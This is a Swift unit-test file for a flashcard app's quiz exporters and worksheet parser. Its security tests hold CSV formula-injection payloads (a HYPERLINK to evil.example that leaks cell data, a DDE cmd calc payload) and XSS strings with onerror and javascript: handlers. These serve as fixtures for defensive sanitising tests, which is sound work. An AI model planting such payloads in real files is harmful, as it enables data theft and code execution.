import XCTest
@testable import CueDeckCore

final class QuizExportTests: XCTestCase {
    func card(_ id: String, _ front: String, _ back: String = "", type: CardType = .basic, wrong: [String] = []) -> Card {
        Card(id: id, type: type, front: front, back: back, wrong: wrong)
    }

    func testPlainTextMath() {
        XCTAssertEqual(QuizItems.plain(#"What is \( \frac{d}{dx} x^2 \)?"#), "What is d/dx x²?")
        XCTAssertEqual(QuizItems.plain(#"<b>Area</b> of a circle: \( \pi r^2 \)"#), "Area of a circle: π r²")
        XCTAssertEqual(QuizItems.texToPlain(#"\sqrt{x+1}"#), "√(x+1)")
        XCTAssertEqual(QuizItems.texToPlain(#"e^{-x}"#), "e⁻ˣ")
        XCTAssertEqual(QuizItems.texToPlain(#"\frac{a+b}{2}"#), "(a+b)/2")
        XCTAssertEqual(QuizItems.texToPlain(#"90^\circ"#), "90°")
    }

    func testClozeBecomesBlank() {
        let c = card("1", "The {{c1::mitochondria}} is the powerhouse of the {{c2::cell}}", type: .cloze)
        let q = QuizItems.question(of: c)
        XCTAssertEqual(q.question, "The ___ is the powerhouse of the cell.")
        XCTAssertEqual(q.correct, "mitochondria")
    }

    func testKinds() {
        XCTAssertEqual(QuizItems.kind("True"), .bool)
        XCTAssertEqual(QuizItems.kind("1776"), .year)
        XCTAssertEqual(QuizItems.kind("45%"), .number)
        XCTAssertEqual(QuizItems.kind("$1,200"), .number)
        XCTAssertEqual(QuizItems.kind("9.8 m/s²"), .number)
        XCTAssertEqual(QuizItems.kind("2x + 3"), .formula)
        XCTAssertEqual(QuizItems.kind("Photosynthesis"), .term)
        XCTAssertTrue(QuizItems.same("The Nile", "nile"))
        XCTAssertTrue(QuizItems.same("1,000", "1000"))
        XCTAssertFalse(QuizItems.same("12", "13"))
    }

    func testCardWrongAnswersComeFirst() {
        let cards = [
            card("1", "Which planet is largest?", "Jupiter", wrong: ["A) Mars", "B) Venus", "Jupiter", "None of the above"]),
            card("2", "Which planet is closest to the sun?", "Mercury"),
            card("3", "Which planet has rings most visibly?", "Saturn"),
        ]
        let (items, skipped) = QuizItems.make(cards)
        XCTAssertTrue(skipped.isEmpty)
        let first = items[0]
        XCTAssertEqual(first.from, .card)
        XCTAssertEqual(Array(first.wrong.prefix(2)), ["Mars", "Venus"], "choice letters dropped, correct and 'none of the above' left out")
        XCTAssertEqual(first.wrong.count, 3, "filled up from the deck")
        XCTAssertFalse(first.wrong.contains("Jupiter"))
    }

    func testNumberSlips() {
        let (items, _) = QuizItems.make([card("1", "How many bones in an adult human?", "206")])
        XCTAssertEqual(items[0].wrong.count, 3)
        XCTAssertTrue(items[0].wrong.allSatisfy { Int($0) != nil && $0 != "206" }, "\(items[0].wrong)")
    }

    func testKahootLimitsSkipLongAnswers() {
        let long = String(repeating: "word ", count: 30)
        let (items, skipped) = QuizItems.make([card("1", "Short question?", long), card("2", "Q?", "")], limits: .kahoot)
        XCTAssertTrue(items.isEmpty)
        XCTAssertEqual(skipped.map(\.reason), ["Answer is over 75 characters", "No answer"])
    }

    func testArrangeIsStableAndCorrect() {
        let it = QuizItem(id: "1", question: "Capital of France?", correct: "Paris", wrong: ["Lyon", "Nice", "Lille"], kind: .term)
        let a = QuizItems.arrange(it), b = QuizItems.arrange(it)
        XCTAssertEqual(a.options, b.options)
        XCTAssertEqual(a.options[a.correct], "Paris")
        XCTAssertEqual(a.options.count, 4)
    }

    func testQuizletAndGimkitAndBlooket() {
        let it = QuizItem(id: "1", question: "Capital,\tof France?", correct: "Paris", wrong: ["Lyon", "Nice"], kind: .term)
        XCTAssertEqual(QuizExport.quizlet([it]), "Capital, of France?\tParis\n")
        let g = QuizExport.gimkit([it]).components(separatedBy: "\r\n")
        XCTAssertEqual(g[0], "Gimkit Spreadsheet Import Template,,,,")
        XCTAssertEqual(g[2], "\"Capital, of France?\",Paris,Lyon,Nice,")
        let b = QuizExport.blooket([it])
        XCTAssertTrue(b.hasPrefix("\"Blooket\nImport Template\""), String(b.prefix(40)).debugDescription)
        let row = b.components(separatedBy: "\n").first { $0.hasPrefix("1,") }!
        XCTAssertTrue(row.contains(",20,"), row)
    }

    func testCSVCellsNeverStartAFormula() {
        // Card text from the sync file or AI: opened in a spreadsheet, these would run.
        let bad = QuizItem(id: "1", question: "=HYPERLINK(\"https://evil.example/?\"&A1,\"Click\")", correct: "@SUM(1+1)*cmd|' /C calc'!A0",
                           wrong: ["+1+1", "-2+3", "\tTab"], kind: .text)
        for text in [QuizExport.csv([bad]), QuizExport.gimkit([bad]), QuizExport.blooket([bad])] {
            for cell in text.components(separatedBy: CharacterSet(charactersIn: ",\r\n")) {
                let c = cell.hasPrefix("\"") ? String(cell.dropFirst()) : cell
                XCTAssertFalse(["=", "+", "-", "@"].contains(c.first.map(String.init) ?? ""), "\(cell) in \(text)")
            }
        }
        XCTAssertEqual(QuizExport.csvCell("=1+1"), "'=1+1")
        XCTAssertEqual(QuizExport.csvCell("-3"), "-3")
        XCTAssertEqual(QuizExport.csvCell("+2.5"), "+2.5")
        XCTAssertEqual(QuizExport.csvCell("-12%"), "-12%")
        XCTAssertEqual(QuizExport.csvCell("Paris"), "Paris")
    }

    func testKahootXlsxIsAValidZip() throws {
        let it = QuizItem(id: "1", question: "2 + 2 = ?", correct: "4", wrong: ["3", "5", "22"], kind: .number)
        let data = QuizExport.kahoot([it])
        XCTAssertEqual(Array(data.prefix(4)), [0x50, 0x4B, 0x03, 0x04])
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let file = dir.appendingPathComponent("k.xlsx")
        try data.write(to: file)
        #if os(macOS)
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/usr/bin/unzip")
        p.arguments = ["-q", "-o", file.path, "-d", dir.appendingPathComponent("x").path]
        try p.run(); p.waitUntilExit()
        XCTAssertEqual(p.terminationStatus, 0, "unzip accepts it")
        let sheet = try String(contentsOf: dir.appendingPathComponent("x/xl/worksheets/sheet1.xml"), encoding: .utf8)
        XCTAssertTrue(sheet.contains("<c r=\"G9\"><v>20</v></c>"), sheet)
        let strings = try String(contentsOf: dir.appendingPathComponent("x/xl/sharedStrings.xml"), encoding: .utf8)
        XCTAssertTrue(strings.contains("2 + 2 = ?"))
        XCTAssertTrue(strings.contains("Question - 120 max length"))
        #endif
    }

    func testAnkiUsesBuiltInNoteTypes() {
        let cards = [card("1", "Q <b>one</b>", "A\tone"), card("2", "The {{c1::cell}} membrane", type: .cloze)]
        let lines = QuizExport.anki(cards, deckName: "Bio::Cells").components(separatedBy: "\n")
        XCTAssertEqual(lines[1], "#html:true")
        XCTAssertEqual(lines[5], "Basic\tCueDeck::Bio Cells\t\tQ <b>one</b>\t\"A\tone\"")
        XCTAssertEqual(lines[6], "Cloze\tCueDeck::Bio Cells\t\tThe {{c1::cell}} membrane\t")
    }

    func testAnkiTextHasNoLiveHTML() {
        // Anki runs card JavaScript, and these fields come from the sync file or the on-device AI.
        let c = Card(id: "1", type: .basic, front: "<img src=x onerror=alert(1)>Q", back: "<script>alert(2)</script>A<svg onload=alert(3)>",
                     hint: "<a href=\"javascript:alert(4)\">h</a>", extra: "<img src=x onerror=alert(5) ")
        let text = QuizExport.anki([c], deckName: "D")
        XCTAssertNil(text.range(of: #"<[a-z][^>]*\son[a-z]+\s*=|<script|javascript:"#, options: [.regularExpression, .caseInsensitive]), text)
        XCTAssertTrue(text.contains("\tQ\tA"), text)
    }

    func testModelWrongAnswersAdded() {
        let it = QuizItem(id: "1", question: "Q?", correct: "Paris", wrong: ["Lyon"], kind: .term, from: .deck)
        let out = QuizItems.adding(["Paris", "Marseille", "Toulouse", "Bordeaux"], to: it, max: 75)
        XCTAssertEqual(out.wrong, ["Marseille", "Toulouse", "Bordeaux"])
        XCTAssertEqual(out.from, .model)
    }

    func testWrongSurvivesPhoneDeckRoundTrip() {
        let draft = DraftCard(type: .basic, front: "Q?", back: "A", wrong: ["B", "C"])
        let entry = PhoneDecks.entry(id: "ios-1", title: "T", cards: [draft], updated: 1)
        let deck = Deck(json: entry)!
        XCTAssertEqual(deck.cards[0].wrong, ["B", "C"])
    }

    /// RFC 4180 rows (quoted cells, "" for a quote, CRLF or LF between rows), as tests/exports-edge.test.js.
    func parseCSV(_ text: String) -> [[String]] {
        var rows: [[String]] = [], row: [String] = [], cell = "", quoted = false
        let c = Array(text.unicodeScalars)
        var i = 0
        while i < c.count {
            let ch = c[i]
            if quoted {
                if ch == "\"" && i + 1 < c.count && c[i + 1] == "\"" { cell.unicodeScalars.append("\""); i += 1 }
                else if ch == "\"" { quoted = false } else { cell.unicodeScalars.append(ch) }
            } else if ch == "\"" { quoted = true }
            else if ch == "," { row.append(cell); cell = "" }
            else if ch == "\r" {}
            else if ch == "\n" { row.append(cell); rows.append(row); row = []; cell = "" }
            else { cell.unicodeScalars.append(ch) }
            i += 1
        }
        if !cell.isEmpty || !row.isEmpty { row.append(cell); rows.append(row) }
        return rows
    }

    func testCSVFormulasKeptAsTextNumbersStayNumbers() {
        let items = [
            QuizItem(id: "1", question: #"=HYPERLINK("http://evil.example","click")"#, correct: "@SUM(A1:A9)",
                     wrong: ["+cmd|' /C calc'!A0", "-2+3", "=1+1"], kind: .term),
            QuizItem(id: "2", question: "What is 5 − 8?", correct: "-3", wrong: ["3", "+3", "-13"], kind: .number),
            QuizItem(id: "3", question: "Slope of y = −2x?", correct: "−2", wrong: ["2", "-0.5"], kind: .number),
            QuizItem(id: "4", question: "Big number?", correct: "1,200", wrong: ["+12.5%", "-1,000.25"], kind: .number),
        ]
        for text in [QuizExport.gimkit(items), QuizExport.blooket(items), QuizExport.csv(items)] {
            for c in parseCSV(text).dropFirst(2).flatMap({ $0 }) where !c.isEmpty {
                let formula = c.range(of: #"^[=+\-@]"#, options: .regularExpression) != nil
                let number = c.range(of: #"^[+-]?[0-9][0-9,]*(\.[0-9]+)?%?$"#, options: .regularExpression) != nil
                XCTAssertTrue(!formula || number, "runs as a formula: \(c)")
            }
        }
        let g = parseCSV(QuizExport.gimkit(items))
        XCTAssertEqual(g[2], [#"'=HYPERLINK("http://evil.example","click")"#, "'@SUM(A1:A9)", "'+cmd|' /C calc'!A0", "'-2+3", "'=1+1"])
        XCTAssertEqual(g[3], ["What is 5 − 8?", "-3", "3", "+3", "-13"], "plain numbers are left alone")
        XCTAssertEqual(Array(g[4].prefix(2)), ["Slope of y = −2x?", "−2"], "a Unicode minus is not a formula")
        XCTAssertEqual(g[5], ["Big number?", "1,200", "+12.5%", "-1,000.25", ""])
        XCTAssertEqual(QuizExport.csvCell("-3\n"), "\"'-3\n\"", "a number with a line break after it is not a plain number")
        XCTAssertEqual(QuizExport.csvCell("\tx"), "'\tx", "as exporters.js: the quote mark comes first, so no quotes are needed")
    }

    func testCSVCarriageReturnsStayInTheirCell() {
        let it = QuizItem(id: "1", question: "Line\r\nbreak\rhere", correct: "a\rb", wrong: [" padded ", "line\r\nbreak"], kind: .term)
        let g = parseCSV(QuizExport.gimkit([it]))
        XCTAssertEqual(g.count, 3)
        XCTAssertEqual(g[2], ["Line break here", "a b", "padded", "line break", ""])
        XCTAssertEqual(QuizExport.quizlet([it]), "Line break here\ta b\n")
    }

    func testNoMoreThanFourAnswers() {
        let many = QuizItem(id: "1", question: "Which is a noble gas?", correct: "Neon",
                            wrong: ["Oxygen", "Nitrogen", "Carbon", "Iron", "Gold"], kind: .term)
        let (options, correct) = QuizItems.arrange(many)
        XCTAssertLessThanOrEqual(options.count, 4)
        XCTAssertEqual(options[correct], "Neon")
        let k = QuizExport.kahootRows([many])[9]!
        XCTAssertFalse(k.contains { $0.col > "H" })
        guard let h = k.first(where: { $0.col == "H" }), case .number(let n) = h.value else { return XCTFail("no correct answer cell") }
        XCTAssertTrue((1...4).contains(n))
        let answer = k.first { $0.col == String(Array("CDEF")[n - 1]) }
        if case .text(let t)? = answer?.value { XCTAssertEqual(t, "Neon") } else { XCTFail("correct answer not in C–F") }
        let b = parseCSV(QuizExport.blooket([many]))[2]
        XCTAssertEqual(b[2 + Int(b[7])! - 1], "Neon")
        XCTAssertEqual(b[6], "20", "the time limit stays in its column")
    }

    func testAnkiUnitSeparatorDoesNotShiftFields() {
        let lines = QuizExport.anki([card("1", "Front\u{1f}with separator", "Back ∑ 🧪", type: .basic)], deckName: "D")
            .components(separatedBy: "\n")
        XCTAssertEqual(lines[5], "Basic\tCueDeck::D\t\tFront with separator\tBack ∑ 🧪")
        XCTAssertFalse(lines.joined().unicodeScalars.contains("\u{1f}"))
        let cr = QuizExport.anki([card("2", "Line 1\rLine 2", "A")], deckName: "D").components(separatedBy: "\n")
        XCTAssertEqual(cr[5], "Basic\tCueDeck::D\t\t\"Line 1\rLine 2\"\tA", "a carriage return is quoted, as exporters.js does")
    }
}

final class AssignmentTextTests: XCTestCase {
    func testNumberedQuestionsChoicesAndAnswers() {
        let page = PageText(number: 1, text: """
        Name: ________  Period 3
        Biology Worksheet: Cells
        1. What organelle makes ATP for
        the cell?
        A) Nucleus
        B) Mitochondria
        C) Ribosome
        D) Golgi body
        Answer: B
        2) Which molecule carries genetic information?   A) DNA  B) Glucose  C) Lipid
        3. Define osmosis.
        Ans: Diffusion of water across a membrane
        Q4: How many chromosomes in a human body cell?
        """)
        let cards = AssignmentText.cards([page])
        XCTAssertEqual(cards.count, 4)
        XCTAssertEqual(cards[0].front, "What organelle makes ATP for the cell?")
        XCTAssertEqual(cards[0].back, "Mitochondria")
        XCTAssertEqual(cards[0].wrong, ["Nucleus", "Ribosome", "Golgi body"])
        XCTAssertEqual(cards[1].front, "Which molecule carries genetic information?<br>A) DNA<br>B) Glucose<br>C) Lipid")
        XCTAssertEqual(cards[1].back, "")
        XCTAssertEqual(cards[2].back, "Diffusion of water across a membrane")
        XCTAssertEqual(cards[3].front, "How many chromosomes in a human body cell?")
        XCTAssertTrue(cards.allSatisfy { $0.page == 1 })
    }

    func testNoQuestionsNoCards() {
        XCTAssertTrue(AssignmentText.cards([PageText(number: 1, text: "Photosynthesis turns light into sugar.")]).isEmpty)
    }
}
